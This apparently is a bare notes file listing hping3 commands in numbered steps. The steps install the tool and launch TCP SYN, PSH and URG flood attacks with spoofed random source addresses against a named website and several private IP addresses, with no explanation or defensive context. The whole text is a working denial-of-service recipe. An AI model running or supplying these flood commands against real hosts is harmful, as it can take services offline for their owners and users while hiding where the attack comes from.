sudo apt-get install hping3 -y
hping3 -c 10000 -d 120 -S -w 64 -p 21 --flood --rand-source www.hping3testsite.com 
hping3 -S --flood -V www.hping3testsite.com 
hping3 -S -P -U --flood -V --rand-source www.hping3testsite.com
sudo hping3 192.168.43.24
sudo hping3 192.168.43.24 --flood -p 80


------------
step1:
Go in /etc 
cd /etc

step2:
install hping
sudo apt-get install hping3 -y

step3: 
sudo hping3 -c 10000 -d 120 -S -w 64 -p 21 --flood --rand-source www.hping3testsite.com

step4:
sudo hping3 -S --flood  -V www.hping3testsite.com

step5:
sudo hping3 -S -P -U --flood -V --rand-source www.hping3testsite.com

step6:
sudo hping3 10.0.2.15

step7:
hping3 10.0.2.15

step8:
sudo ping 10.0.2.15

step9:
sudo hping3 192.168.43.24 --flood -p 80